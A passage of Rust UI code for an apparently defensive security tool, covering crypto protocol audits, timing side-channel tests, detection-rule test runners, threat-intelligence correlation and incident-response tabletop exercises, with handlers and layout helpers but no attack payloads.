            let msg = format!("Invalid OAuthFlowSample JSON: {err}");
            app.blue_crypto.crypto_findings.clear();
            app.blue_crypto.crypto_error = Some(msg.clone());
            app.toast(Tone::Danger, msg);
        }
    }
}

fn run_saml_audit_action(app: &mut App) {
    let raw = app.blue_crypto.saml_input.clone();
    match audit_saml_assertion(&raw) {
        Ok(findings) => {
            let count = findings.len();
            app.blue_crypto.crypto_findings = findings;
            app.blue_crypto.crypto_error = None;
            app.toast(
                if count == 0 {
                    Tone::Success
                } else {
                    Tone::Warning
                },
                format!("SAML 2.0 XML audit complete: {count} finding(s)."),
            );
        }
        Err(err) => {
            let msg = format!("SAML audit error: {err}");
            app.blue_crypto.crypto_findings.clear();
            app.blue_crypto.crypto_error = Some(msg.clone());
            app.toast(Tone::Danger, msg);
        }
    }
}

fn run_nonce_audit_action(app: &mut App) {
    let raw = app.blue_crypto.nonce_input.clone();
    match serde_json::from_str::<Vec<NonceSample>>(&raw) {
        Ok(samples) => {
            let findings = detect_nonce_iv_reuse(&samples);
            let count = findings.len();
            app.blue_crypto.crypto_findings = findings;
            app.blue_crypto.crypto_error = None;
            app.toast(
                if count == 0 {
                    Tone::Success
                } else {
                    Tone::Danger
                },
                format!(
                    "Checked {} nonce sample(s): {count} finding(s).",
                    samples.len()
                ),
            );
        }
        Err(err) => {
            let msg = format!("Invalid NonceSample JSON array: {err}");
            app.blue_crypto.crypto_findings.clear();
            app.blue_crypto.crypto_error = Some(msg.clone());
            app.toast(Tone::Danger, msg);
        }
    }
}

fn run_timing_analysis_action(app: &mut App) {
    let base_res = parse_timing_csv(&app.blue_crypto.timing_baseline_input);
    let cand_res = parse_timing_csv(&app.blue_crypto.timing_candidate_input);
    match (base_res, cand_res) {
        (Ok(base), Ok(cand)) => {
            let report = analyze_timing_side_channel(&base, &cand);
            let verdict = TimingVerdict::of(&report);
            if let Some(finding) = report.finding.clone() {
                app.blue_crypto
                    .crypto_findings
                    .retain(|f| f.category != CryptoAuditCategory::TimingSideChannel);
                app.blue_crypto.crypto_findings.insert(0, finding);
            } else {
                app.blue_crypto
                    .crypto_findings
                    .retain(|f| f.category != CryptoAuditCategory::TimingSideChannel);
            }
            app.blue_crypto.timing_report = Some(report);
            app.blue_crypto.crypto_error = None;
            app.toast(verdict.tone, verdict.toast);
        }
        (Err(e), _) | (_, Err(e)) => {
            app.blue_crypto.timing_report = None;
            app.blue_crypto
                .crypto_findings
                .retain(|f| f.category != CryptoAuditCategory::TimingSideChannel);
            app.blue_crypto.crypto_error = Some(e.clone());
            app.toast(Tone::Danger, e);
        }
    }
}

/// What a Welch's t-test report says, for its stat, its tag and its toast. Too few readings or
/// no variance leave t undefined: the test says nothing, which is not "constant-time".
struct TimingVerdict {
    value: String,
    caption: String,
    tag: &'static str,
    tone: Tone,
    toast: String,
}

impl TimingVerdict {
    fn of(tr: &TimingAnalysisReport) -> Self {
        let t_abs = tr.welch_t.abs();
        if tr.insufficient_samples {
            let caption = format!("Needs {MIN_TIMING_SAMPLES_PER_CLASS}+ readings in each series");
            return Self {
                value: "N/A".to_string(),
                toast: format!("Welch's t-test inconclusive: {caption}."),
                caption,
                tag: "Insufficient samples",
                tone: Tone::Warning,
            };
        }
        if tr.zero_variance {
            let caption = "Both series have zero variance".to_string();
            return Self {
                value: "|t| undefined".to_string(),
                toast: format!("Welch's t-test inconclusive: {caption}."),
                caption,
                tag: "Zero variance",
                tone: Tone::Warning,
            };
        }
        if tr.significant_leak {
            Self {
                value: format!("|t|={t_abs:.2}"),
                caption: format!("Leak >= {WELCH_SIGNIFICANCE_THRESHOLD:.1} (CWE-208)"),
                tag: "Timing leak (CWE-208)",
                tone: Tone::Danger,
                toast: format!(
                    "Welch's t-test complete: |t| = {t_abs:.2} (significant timing leak)."
                ),
            }
        } else {
            Self {
                value: format!("|t|={t_abs:.2}"),
                caption: format!("Below {WELCH_SIGNIFICANCE_THRESHOLD:.1} threshold"),
                tag: "Constant-time OK",
                tone: Tone::Success,
                toast: format!(
                    "Welch's t-test complete: |t| = {t_abs:.2} (within constant-time threshold)."
                ),
            }
        }
    }
}

fn run_zeroization_audit_action(app: &mut App) {
    let raw = app.blue_crypto.zeroize_input.clone();
    let findings = audit_key_zeroization_source(&raw);
    let count = findings.len();
    app.blue_crypto.crypto_findings = findings;
    app.blue_crypto.crypto_error = None;
    app.toast(
        if count == 0 {
            Tone::Success
        } else {
            Tone::Warning
        },
        format!("Key zeroization audit complete: {count} finding(s)."),
    );
}

fn run_active_crypto_tool_action(app: &mut App) {
    match app.blue_crypto.crypto_tool {
        CryptoTool::OAuthOidc => run_oauth_audit_action(app),
        CryptoTool::SamlXml => run_saml_audit_action(app),
        CryptoTool::NonceAndTiming => {
            run_nonce_audit_action(app);
            let nonce_error = app.blue_crypto.crypto_error.take();
            run_timing_analysis_action(app);
            // A timing run that succeeds must not hide the nonce input's error.
            if nonce_error.is_some() {
                app.blue_crypto.crypto_error = nonce_error;
            }
        }
        CryptoTool::KeyZeroization => run_zeroization_audit_action(app),
    }
}

fn run_kat_vectors_action(app: &mut App) {
    let report = run_crypto_test_vectors();
    let passed = report.passed;
    let total = report.total;
    let ok = report.all_passed;
    app.blue_crypto.kat_report = Some(report);
    app.toast(
        if ok { Tone::Success } else { Tone::Danger },
        format!("NIST/RFC Known-Answer Tests: {passed}/{total} passed."),
    );
}

fn switch_detection_engine_action(app: &mut App, kind: DetectionRuleKind) {
    let (rule, fixtures) = sample_detection_bundle(kind);
    app.blue_crypto.det_kind = kind;
    app.blue_crypto.det_kind_open = false;
    app.blue_crypto.det_rule_input = rule;
    app.blue_crypto.det_fixtures_input = fixtures;
    run_detection_suite_action(app, false);
}

fn run_detection_suite_action(app: &mut App, notify: bool) {
    let rule = DetectionRuleInput {
        kind: app.blue_crypto.det_kind,
        source: app.blue_crypto.det_rule_input.clone(),
    };
    let cases =
        match serde_json::from_str::<Vec<DetectionTestCase>>(&app.blue_crypto.det_fixtures_input) {
            Ok(c) => c,
            Err(err) => {
                let msg = format!("Invalid DetectionTestCase JSON array: {err}");
                app.blue_crypto.det_report = None;
                app.blue_crypto.det_pack = None;
                app.blue_crypto.det_error = Some(msg.clone());
                if notify {
                    app.toast(Tone::Danger, msg);
                }
                return;
            }
        };

    match run_detection_test_suite(&rule, &cases) {
        Ok(report) => {
            let passed = report.passed;
            let tp = report.tp;
            let fp = report.fp;
            let tn = report.tn;
            let fn_count = report.fn_count;
            app.blue_crypto.det_report = Some(report);
            app.blue_crypto.det_error = None;
            match export_detection_rule_pack(&rule) {
                Ok(pack) => app.blue_crypto.det_pack = Some(pack),
                Err(err) => {
                    app.blue_crypto.det_pack = None;
                    app.blue_crypto.det_error = Some(err.to_string());
                }
            }
            if notify {
                app.toast(
                    if passed { Tone::Success } else { Tone::Warning },
                    format!(
                        "Detection suite {}: TP={tp} FP={fp} TN={tn} FN={fn_count}.",
                        if passed { "passed" } else { "failed" }
                    ),
                );
            }
        }
        Err(err) => {
            let msg = err.to_string();
            app.blue_crypto.det_report = None;
            app.blue_crypto.det_pack = None;
            app.blue_crypto.det_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, format!("Detection suite error: {msg}"));
            }
        }
    }
}

fn export_detection_pack_action(app: &mut App) {
    let rule = DetectionRuleInput {
        kind: app.blue_crypto.det_kind,
        source: app.blue_crypto.det_rule_input.clone(),
    };
    match export_detection_rule_pack(&rule) {
        Ok(pack) => {
            let name = pack.rule_name.clone();
            app.blue_crypto.det_pack = Some(pack);
            app.blue_crypto.det_error = None;
            app.toast(
                Tone::Success,
                format!("Exported Git-ready Sigma YAML / KQL / SPL pack for '{name}'."),
            );
        }
        Err(err) => {
            let msg = err.to_string();
            app.blue_crypto.det_pack = None;
            app.blue_crypto.det_error = Some(msg.clone());
            app.toast(Tone::Danger, format!("Rule pack export failed: {msg}"));
        }
    }
}

fn correlate_cti_action(app: &mut App, notify: bool) {
    let kev_raw = app.blue_crypto.kev_input.clone();
    let stix_raw = app.blue_crypto.stix_input.clone();

    let kev = match parse_kev_catalog(&kev_raw) {
        Ok(entries) => entries,
        Err(err) => {
            let msg = format!("KEV parse error: {err}");
            app.blue_crypto.clear_cti();
            app.blue_crypto.cti_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, msg);
            }
            return;
        }
    };
    let stix = match parse_stix_bundle(&stix_raw) {
        Ok(summary) => summary,
        Err(err) => {
            let msg = format!("STIX 2.1 parse error: {err}");
            app.blue_crypto.clear_cti();
            app.blue_crypto.cti_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, msg);
            }
            return;
        }
    };

    let (mut graph, mut findings) = if let Some(host) = app.host.as_ref() {
        let g = host.store.load_asset_graph().unwrap_or_default();
        let f = host.store.list_findings().unwrap_or_default();
        (g, f)
    } else {
        (AssetGraph::new(), Vec::new())
    };

    let ws_assets = graph.node_count();
    let ws_findings = findings.len();
    if app.blue_crypto.cti_include_sample_target {
        augment_with_sample_cti_target(&mut graph, &mut findings);
    }

    let report = correlate_cti_with_assets(&graph, &findings, &kev, &stix);
    let kev_hits = report.kev_hit_count;
    let ioc_hits = report.stix_ioc_hit_count;
    let kev_len = kev.len();
    let stix_iocs = stix.iocs.len();

    app.blue_crypto.kev_entries = kev;
    app.blue_crypto.stix_summary = Some(stix);
    app.blue_crypto.workspace_asset_count = ws_assets;
    app.blue_crypto.workspace_finding_count = ws_findings;
    app.blue_crypto.cti_report = Some(report);
    app.blue_crypto.cti_error = None;

    if notify {
        app.toast(
            Tone::Success,
            format!(
                "Parsed {kev_len} KEV(s) & {stix_iocs} STIX IOC(s); correlated {kev_hits} KEV hit(s), {ioc_hits} IOC hit(s)."
            ),
        );
    }
}

fn switch_audit_source_action(app: &mut App, source: AuditLogSource) {
    app.blue_crypto.audit_source = source;
    app.blue_crypto.audit_source_open = false;
    app.blue_crypto.audit_input = sample_audit_log(source);
    run_audit_assessment_action(app, true);
}

fn run_audit_assessment_action(app: &mut App, notify: bool) {
    let source = app.blue_crypto.audit_source;
    let raw = app.blue_crypto.audit_input.clone();
    match ingest_audit_timeline(source, &raw) {
        Ok(timeline) => {
            let report = run_compromise_assessment(&timeline);
            let finding_count = report.findings.len();
            let risk = report.risk_score;
            app.blue_crypto.audit_timeline = Some(timeline);
            app.blue_crypto.audit_report = Some(report);
            app.blue_crypto.audit_error = None;
            if notify {
                app.toast(
                    if finding_count > 0 {
                        Tone::Warning
                    } else {
                        Tone::Success
                    },
                    format!(
                        "Compromise assessment ({source}): {finding_count} finding(s), risk {risk}/100."
                    ),
                );
            }
        }
        Err(err) => {
            let msg = format!("Audit log ingest failed: {err}");
            app.blue_crypto.audit_timeline = None;
            app.blue_crypto.audit_report = None;
            app.blue_crypto.audit_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, msg);
            }
        }
    }
}

fn run_purple_mttd_action(app: &mut App, notify: bool) {
    let raw = app.blue_crypto.purple_input.clone();
    match serde_json::from_str::<Vec<PurpleSimulationEvent>>(&raw) {
        Ok(sims) => {
            let report = compute_purple_mttd(&sims);
            let rate_pct = report.detection_rate * 100.0;
            let blind = report.blind_spots.len();
            app.blue_crypto.purple_report = Some(report);
            app.blue_crypto.purple_error = None;
            if notify {
                app.toast(
                    if blind > 0 {
                        Tone::Warning
                    } else {
                        Tone::Success
                    },
                    format!("Purple MTTD: {rate_pct:.0}% detected, {blind} blind spot(s)."),
                );
            }
        }
        Err(err) => {
            let msg = format!("Invalid PurpleSimulationEvent JSON array: {err}");
            app.blue_crypto.purple_report = None;
            app.blue_crypto.purple_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, msg);
            }
        }
    }
}

fn start_tabletop_scenario_action(app: &mut App, scenario_idx: usize, notify: bool) {
    let Some(scenario) = app
        .blue_crypto
        .tabletop_scenarios
        .get(scenario_idx)
        .cloned()
    else {
        return;
    };
    match TabletopSession::start(&scenario.id) {
        Ok(session) => {
            let first_choice = session
                .current_inject()
                .and_then(|inj| inj.choices.first())
                .map(|c| c.id.clone());
            app.blue_crypto.tabletop_scenario_idx = scenario_idx;
            app.blue_crypto.tabletop_scenario_open = false;
            app.blue_crypto.tabletop_session = Some(session);
            app.blue_crypto.tabletop_selected_choice = first_choice;
            app.blue_crypto.tabletop_rationale_input.clear();
            app.blue_crypto.tabletop_aar = None;
            app.blue_crypto.tabletop_error = None;
            if notify {
                app.toast(
                    Tone::Success,
                    format!("Started tabletop scenario: {}.", scenario.title),
                );
            }
        }
        Err(err) => {
            let msg = err.to_string();
            app.blue_crypto.tabletop_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, msg);
            }
        }
    }
}

fn advance_tabletop_action(app: &mut App) {
    let Some(choice_id) = app.blue_crypto.tabletop_selected_choice.clone() else {
        app.toast(Tone::Warning, "Select a response choice before advancing.");
        return;
    };
    let rationale = app.blue_crypto.tabletop_rationale_input.clone();
    let Some(session) = app.blue_crypto.tabletop_session.as_mut() else {
        app.toast(Tone::Warning, "Start a tabletop scenario first.");
        return;
    };
    match session.advance(&choice_id, &rationale) {
        Ok(eval) => {
            let earned = eval.earned_points;
            let max = eval.max_points;
            let next_choice = session
                .current_inject()
                .and_then(|inj| inj.choices.first())
                .map(|c| c.id.clone());
            let completed = session.is_complete();
            app.blue_crypto.tabletop_selected_choice = next_choice;
            app.blue_crypto.tabletop_rationale_input.clear();
            app.blue_crypto.tabletop_error = None;
            app.toast(
                Tone::Success,
                if completed {
                    format!("Recorded final decision ({earned}/{max} pts). Ready to finalize AAR.")
                } else {
                    format!("Inject scored {earned}/{max} pts; advanced to next inject.")
                },
            );
        }
        Err(err) => {
            let msg = err.to_string();
            app.blue_crypto.tabletop_error = Some(msg.clone());
            app.toast(Tone::Danger, format!("Tabletop advance error: {msg}"));
        }
    }
}

fn finalize_tabletop_action(app: &mut App) {
    let Some(session) = app.blue_crypto.tabletop_session.as_ref() else {
        return;
    };
    match session.finalize() {
        Ok(aar) => {
            let score = aar.score;
            let grade = aar.grade;
            app.blue_crypto.tabletop_aar = Some(aar);
            app.blue_crypto.tabletop_error = None;
            app.toast(
                Tone::Success,
                format!("Finalized NIST SP 800-61r3 AAR: {score}/100 ({grade})."),
            );
        }
        Err(err) => {
            let msg = err.to_string();
            app.blue_crypto.tabletop_error = Some(msg.clone());
            app.toast(Tone::Warning, msg);
        }
    }
}

// ---- UTF-8 Safe Formatting & Visual Helpers -----------------------------------------------

fn truncate_chars(s: &str, max_chars: usize) -> String {
    let mut out: String = s.chars().take(max_chars).collect();
    if s.chars().count() > max_chars {
        out.push('…');
    }
    out
}

fn crypto_severity_tone(sev: CryptoAuditSeverity) -> Tone {
    match sev {
        CryptoAuditSeverity::Critical | CryptoAuditSeverity::High => Tone::Danger,
        CryptoAuditSeverity::Medium => Tone::Warning,
        CryptoAuditSeverity::Low | CryptoAuditSeverity::Info => Tone::Neutral,
    }
}

fn crypto_severity_label(sev: CryptoAuditSeverity) -> &'static str {
    match sev {
        CryptoAuditSeverity::Critical => "Critical",
        CryptoAuditSeverity::High => "High",
        CryptoAuditSeverity::Medium => "Medium",
        CryptoAuditSeverity::Low => "Low",
        CryptoAuditSeverity::Info => "Info",
    }
}

fn crypto_category_label(cat: CryptoAuditCategory) -> &'static str {
    match cat {
        CryptoAuditCategory::OAuthOidc => "oauth-oidc",
        CryptoAuditCategory::Saml => "saml",
        CryptoAuditCategory::NonceIvReuse => "nonce-iv",
        CryptoAuditCategory::TimingSideChannel => "timing",
        CryptoAuditCategory::KeyZeroization => "zeroization",
        CryptoAuditCategory::TestVector => "kat",
    }
}

fn forensic_severity_tone(sev: ForensicSeverity) -> Tone {
    match sev {
        ForensicSeverity::Critical | ForensicSeverity::High => Tone::Danger,
        ForensicSeverity::Medium => Tone::Warning,
        ForensicSeverity::Low => Tone::Neutral,
    }
}

fn forensic_severity_label(sev: ForensicSeverity) -> &'static str {
    match sev {
        ForensicSeverity::Critical => "Critical",
        ForensicSeverity::High => "High",
        ForensicSeverity::Medium => "Medium",
        ForensicSeverity::Low => "Low",
    }
}

/// A lowercase word the product stores (`"advanced"`), as a sentence-case label (`"Advanced"`).
fn sentence_case(word: &str) -> String {
    let mut chars = word.chars();
    chars.next().map_or_else(String::new, |first| {
        first.to_uppercase().chain(chars).collect()
    })
}

/// The height of an editor well that shares a scroll with other sections.
const STACKED_EDITOR_H: f32 = 180.0;

/// An editor well edge to edge in a scroll of sections, where it cannot grow into the height.
fn editor_well(cx: &Cx, key: &str, editor: CodeEditor<App>) -> El<App> {
    col()
        .w_full()
        .h(STACKED_EDITOR_H)
        .shrink(0.0)
        .child(ui::code_editor(cx, key, editor))
}

/// A stat on the island: its label, the figure in the tone's ink, the figure's context under it.
/// No box: stats sit side by side in a [`stats`] row.
fn metric_tile(
    cx: &Cx,
    key: &str,
    title: &str,
    value: String,
    caption: String,
    tone: Tone,
) -> El<App> {
    let t = cx.theme();
    let ink = match tone {
        Tone::Danger => t.colors.danger,
        Tone::Warning => t.colors.warning,
        Tone::Success => t.colors.success,
        _ => t.colors.text_strong,
    };
    col()
        .key(key)
        .min_w(0.0)
        .max_w(STAT_MAX_W)
        .align(Align::Start)
        .gap(space::XXS)
        .child(
            ui::text::label(t, title)
                .min_w(0.0)
                .tooltip(title.to_string()),
        )
        .child(
            ui::text::title(t, value.clone())
                .tabular_nums()
                .color(ink)
                .min_w(0.0)
                .tooltip(value),
        )
        .child(
            ui::text::caption(t, caption.clone())
                .min_w(0.0)
                .tooltip(caption),
        )
}

/// The widest a stat grows: a long figure (a digest) truncates under its tooltip.
const STAT_MAX_W: f32 = 320.0;

/// A row of [`metric_tile`] stats, 24 apart, wrapping when the region is narrow.
fn stats(key: &str, tiles: impl IntoIterator<Item = El<App>>) -> El<App> {
    wrap_row().key(key).w_full().gap(space::XL).children(tiles)
}

/// The rows of a list on the island: a hairline between each two, no box round any.
fn hairline_rows(cx: &Cx, key: &str, rows: impl IntoIterator<Item = El<App>>) -> El<App> {
    let t = cx.theme();
    let mut list = col().key(key).w_full();
    for (idx, r) in rows.into_iter().enumerate() {
        if idx > 0 {
            list = list.child(ui::divider(t));
        }
        list = list.child(r.pad_xy(0.0, space::SM));
    }
    list
}

// ---- Main View ----------------------------------------------------------------------------

pub fn view(app: &App, cx: &Cx) -> El<App> {
    let t = cx.theme();
    let pane_w = app.pane_width(cx, Pane::BlueCrypto);
    let size = app.pane_size(cx, Pane::BlueCrypto);
    let tab_fold_size = if pane_w > 0.0 && pane_w < 860.0 {
        Size::Compact
    } else {
        size
    };

    let tabs = ui::segmented("blue-crypto-tabs", "Crypto & Blue Ops sections", TAB_LABELS)
        .selected(Some(app.blue_crypto.tab.index()))
        .on_select(|s, _, idx| {
            s.blue_crypto.tab = BlueCryptoTab::from_index(idx);
            s.blue_crypto.tab_menu_open = false;
        })
        .fold(tab_fold_size, app.blue_crypto.tab_menu_open, |s, open| {
            s.blue_crypto.tab_menu_open = open;
        })
        .build(cx);

    let tabs_w = if tab_fold_size == Size::Compact {
        204.0
    } else {
        536.0
    };

    let mut tb = ui::toolbar("blue-crypto-toolbar", pane_w).start(Item::new(tabs, tabs_w));

    match app.blue_crypto.tab {
        BlueCryptoTab::CryptoAudit => {
            tb = tb
                .end(
                    Item::new(
                        ui::button(cx, "blue-crypto-run-kat", "Run NIST/RFC KATs", Kind::Quiet)
                            .icon(Builtin::Check)
                            .on_press(|s: &mut App, _| run_kat_vectors_action(s))
                            .build(cx),
                        164.0,
                    )
                    .fold(
                        1,
                        MenuOption::new("Run NIST/RFC KATs").on_press(|s: &mut App, _| {
                            run_kat_vectors_action(s);
                        }),
                    ),
                )
                .end(Item::new(
                    ui::button(
                        cx,
                        "blue-crypto-run-audit",
                        "Run Crypto Audit",
                        Kind::Primary,
                    )
                    .icon(Builtin::Play)
                    .on_press(|s: &mut App, _| run_active_crypto_tool_action(s))
                    .build(cx),
                    152.0,
                ));
        }
        BlueCryptoTab::DetectionRunner => {
            tb = tb
                .end(
                    Item::new(
                        ui::button(
                            cx,
                            "blue-crypto-det-export",
                            "Export Rule Pack",
                            Kind::Quiet,
                        )
                        .icon(Builtin::Download)
                        .on_press(|s: &mut App, _| export_detection_pack_action(s))
                        .build(cx),
                        146.0,
                    )
                    .fold(
                        1,
                        MenuOption::new("Export Rule Pack").on_press(|s: &mut App, _| {
                            export_detection_pack_action(s);
                        }),
                    ),
                )
                .end(Item::new(
                    ui::button(cx, "blue-crypto-det-run", "Run Test Suite", Kind::Primary)
                        .icon(Builtin::Play)
                        .on_press(|s: &mut App, _| run_detection_suite_action(s, true))
                        .build(cx),
                    140.0,
                ));
        }
        BlueCryptoTab::CtiForensics => {
            tb = tb
                .end(
                    Item::new(
                        ui::button(cx, "blue-crypto-purple-run", "Compute MTTD", Kind::Quiet)
                            .icon(Builtin::ChartLine)
                            .on_press(|s: &mut App, _| run_purple_mttd_action(s, true))
                            .build(cx),
                        140.0,
                    )
                    .fold(
                        1,
                        MenuOption::new("Compute Purple MTTD").on_press(|s: &mut App, _| {
                            run_purple_mttd_action(s, true);
                        }),
                    ),
                )
                .end(Item::new(
                    ui::button(
                        cx,
                        "blue-crypto-cti-run-all",
                        "Run CTI & DFIR",
                        Kind::Primary,
                    )
                    .icon(Builtin::Shield)
                    .on_press(|s: &mut App, _| {
                        correlate_cti_action(s, true);
                        run_audit_assessment_action(s, true);
                        run_purple_mttd_action(s, false);
                    })
                    .build(cx),
                    144.0,
                ));
        }
        BlueCryptoTab::IrTabletop => {
            let scenario_idx = app.blue_crypto.tabletop_scenario_idx;
            let session_complete = app
                .blue_crypto
                .tabletop_session
                .as_ref()
                .is_some_and(TabletopSession::is_complete);
            tb = tb.end(
                Item::new(
                    ui::button(cx, "blue-crypto-tt-restart", "Restart", Kind::Quiet)
                        .icon(Builtin::Refresh)
                        .on_press(move |s: &mut App, _| {
                            start_tabletop_scenario_action(s, scenario_idx, true)
                        })
                        .build(cx),
                    102.0,
                )
                .fold(
                    1,
                    MenuOption::new("Restart Scenario").on_press(move |s: &mut App, _| {
                        start_tabletop_scenario_action(s, scenario_idx, true);
                    }),
                ),
            );
            if session_complete {
                tb = tb.end(Item::new(
                    ui::button(cx, "blue-crypto-tt-finalize", "Finalize AAR", Kind::Primary)
                        .icon(Builtin::Check)
                        .on_press(|s: &mut App, _| finalize_tabletop_action(s))
                        .build(cx),
                    136.0,
                ));
            } else {
                tb = tb.end(Item::new(
                    ui::button(
                        cx,
                        "blue-crypto-tt-submit",
                        "Submit Decision",
                        Kind::Primary,
                    )
                    .icon(Builtin::Play)
                    .on_press(|s: &mut App, _| advance_tabletop_action(s))
                    .build(cx),
                    152.0,
                ));
            }
        }
    }

    let body = match app.blue_crypto.tab {
        BlueCryptoTab::CryptoAudit => view_crypto_tab(app, cx, size),
        BlueCryptoTab::DetectionRunner => view_detection_tab(app, cx, size),
        BlueCryptoTab::CtiForensics => view_cti_forensics_tab(app, cx, size),
        BlueCryptoTab::IrTabletop => view_tabletop_tab(app, cx, size),
    };

    col()
        .key("blue-crypto-root")
        .w_full()
        .h_full()
        .child(tb.build(app, cx))
        .child(ui::divider(t))
        .child(body)
}

// ---- Tab 1: Crypto & Protocols (W16) ------------------------------------------------------

fn view_crypto_tab(app: &App, cx: &Cx, size: Size) -> El<App> {
    let t = cx.theme();
    let tk = Tokens::of(t);
    let st = &app.blue_crypto;

    let tool_select = ui::select("blue-crypto-tool-select", "Crypto verifier")
        .options(CRYPTO_TOOL_LABELS)
        .selected(Some(st.crypto_tool.index()))
        .open(st.crypto_tool_open)
        .on_open(|s, open| s.blue_crypto.crypto_tool_open = open)
        .on_choose(|s, idx| {
            s.blue_crypto.crypto_tool = CryptoTool::from_index(idx);
            s.blue_crypto.crypto_tool_open = false;
            run_active_crypto_tool_action(s);
        })
        .max_w(240.0)
        .build(cx);

    let quick_tools = wrap_row()
        .gap(space::XS)
        .align(Align::Center)
        .child(
            ui::button(cx, "blue-crypto-tool-oauth", "OAuth/OIDC", Kind::Ghost)
                .on_press(|s: &mut App, _| {
                    s.blue_crypto.crypto_tool = CryptoTool::OAuthOidc;
                    run_oauth_audit_action(s);
                })
                .build(cx),
        )
        .child(
            ui::button(cx, "blue-crypto-tool-saml", "SAML XML", Kind::Ghost)
                .on_press(|s: &mut App, _| {
                    s.blue_crypto.crypto_tool = CryptoTool::SamlXml;
                    run_saml_audit_action(s);
                })
                .build(cx),
        )
        .child(
            ui::button(
                cx,
                "blue-crypto-tool-nonce-timing",
                "Nonce & Timing",
                Kind::Ghost,
            )
            .on_press(|s: &mut App, _| {
                s.blue_crypto.crypto_tool = CryptoTool::NonceAndTiming;
                run_active_crypto_tool_action(s);
            })
            .build(cx),
        )
        .child(
            ui::button(cx, "blue-crypto-tool-zeroize", "Zeroization", Kind::Ghost)
                .on_press(|s: &mut App, _| {
                    s.blue_crypto.crypto_tool = CryptoTool::KeyZeroization;
                    run_zeroization_audit_action(s);
                })
                .build(cx),
        );

    let mut left_scroll = col()
        .key("blue-crypto-audit-input-scroll")
        .w_full()
        .pad_xy(tk.inset, tk.block)
        .gap(tk.block)
        .child(
            wrap_row()
                .gap(space::SM)
                .align(Align::Center)
                .child(tool_select)
                .child(quick_tools),
        );

    let editor = match st.crypto_tool {
        CryptoTool::OAuthOidc => {
            left_scroll = left_scroll
                .child(
                    wrap_row()
                        .gap(space::XS)
                        .align(Align::Center)
                        .child(
                            ui::button(
                                cx,
                                "blue-crypto-oauth-vuln",
                                "Load Vulnerable Flow",
                                Kind::Quiet,
                            )
                            .on_press(|s: &mut App, _| {
                                s.blue_crypto.oauth_input = sample_oauth_flow_json(false);
                                run_oauth_audit_action(s);
                            })
                            .build(cx),
                        )
                        .child(
                            ui::button(
                                cx,
                                "blue-crypto-oauth-safe",
                                "Load RFC 9700 Hardened",
                                Kind::Ghost,
                            )
                            .on_press(|s: &mut App, _| {
                                s.blue_crypto.oauth_input = sample_oauth_flow_json(true);
                                run_oauth_audit_action(s);
                            })
                            .build(cx),
                        ),
                )
                .child(
                    ui::text::body(
                        t,
                        "OAuthFlowSample JSON checked against RFC 9700 (PKCE S256, state/nonce reuse, exact redirect_uri, JWT alg).",
                    )
                    .color(t.colors.text_muted),
                );
            CodeEditor::new(
                "blue-crypto-oauth-input",
                "OAuth2/OIDC flow JSON",
                st.oauth_input.as_str(),
            )
            .language("json")
            .on_change(|s: &mut App, _, v| s.blue_crypto.oauth_input = v)
        }
        CryptoTool::SamlXml => {
            left_scroll = left_scroll
                .child(
                    wrap_row()
                        .gap(space::XS)
                        .align(Align::Center)
                        .child(
                            ui::button(
                                cx,
                                "blue-crypto-saml-xsw",
                                "Load XSW / SHA-1 Sample",
                                Kind::Quiet,
                            )
                            .on_press(|s: &mut App, _| {
                                s.blue_crypto.saml_input = sample_saml_xml(false);
                                run_saml_audit_action(s);
                            })
                            .build(cx),
                        )
                        .child(
                            ui::button(
                                cx,
                                "blue-crypto-saml-safe",
                                "Load Signed Hardened",
                                Kind::Ghost,
                            )
                            .on_press(|s: &mut App, _| {
                                s.blue_crypto.saml_input = sample_saml_xml(true);
                                run_saml_audit_action(s);
                            })
                            .build(cx),
                        ),
                )
                .child(
                    ui::text::body(
                        t,
                        "Bounded SAML 2.0 XML inspector (XXE/DTD, missing Signature, multi-Assertion XSW, NameID comments, SHA-1).",
                    )
                    .color(t.colors.text_muted),
                );
            CodeEditor::new(
                "blue-crypto-saml-input",
                "SAML 2.0 XML assertion",
                st.saml_input.as_str(),
            )
            .language("xml")
            .on_change(|s: &mut App, _, v| s.blue_crypto.saml_input = v)
        }
        CryptoTool::NonceAndTiming => {
            left_scroll = left_scroll
                .child(ui::text::body_strong(
                    t,
                    "Welch's t-test Timing Side-Channel Analyzer (|t| >= 4.5)",
                ))
                .child(
                    wrap_row()
                        .gap(space::XS)
                        .align(Align::Center)
                        .child(
                            ui::button(
                                cx,
                                "blue-crypto-timing-leaky",
                                "Load Leaky Sample",
                                Kind::Quiet,
                            )
                            .on_press(|s: &mut App, _| {
                                let (b, c) = sample_timing_series(true);
                                s.blue_crypto.timing_baseline_input = b;
                                s.blue_crypto.timing_candidate_input = c;
                                run_timing_analysis_action(s);
                            })
                            .build(cx),
                        )
                        .child(
                            ui::button(
                                cx,
                                "blue-crypto-timing-ct",
                                "Load Constant-Time",
                                Kind::Ghost,
                            )
                            .on_press(|s: &mut App, _| {
                                let (b, c) = sample_timing_series(false);
                                s.blue_crypto.timing_baseline_input = b;
                                s.blue_crypto.timing_candidate_input = c;
                                run_timing_analysis_action(s);
                            })
                            .build(cx),
                        ),
                )
                .child(
                    ui::labeled_field(
                        cx,
                        "Base ns",
                        ui::field(
                            cx,
                            "blue-crypto-timing-baseline",
                            "Baseline timing (ns, CSV)",
                            st.timing_baseline_input.clone(),
                        )
                        .on_change(|s: &mut App, _, v| s.blue_crypto.timing_baseline_input = v)
                        .build(cx)
                        .grow(1.0)
                        .min_w(0.0),
                    )
                    .w_full(),
                )
                .child(
                    ui::labeled_field(
                        cx,
                        "Cand ns",
                        ui::field(
                            cx,
                            "blue-crypto-timing-candidate",
                            "Candidate timing (ns, CSV)",
                            st.timing_candidate_input.clone(),
                        )
                        .on_change(|s: &mut App, _, v| s.blue_crypto.timing_candidate_input = v)
                        .build(cx)
                        .grow(1.0)
                        .min_w(0.0),
                    )
                    .w_full(),
                )
                .child(ui::text::body_strong(
                    t,
                    "Nonce / IV Reuse & Predictability",
                ));
            CodeEditor::new(
                "blue-crypto-nonce-input",
                "NonceSample JSON array",
                st.nonce_input.as_str(),
            )
            .language("json")
            .on_change(|s: &mut App, _, v| s.blue_crypto.nonce_input = v)
        }
        CryptoTool::KeyZeroization => {
            left_scroll = left_scroll
                .child(
                    wrap_row()
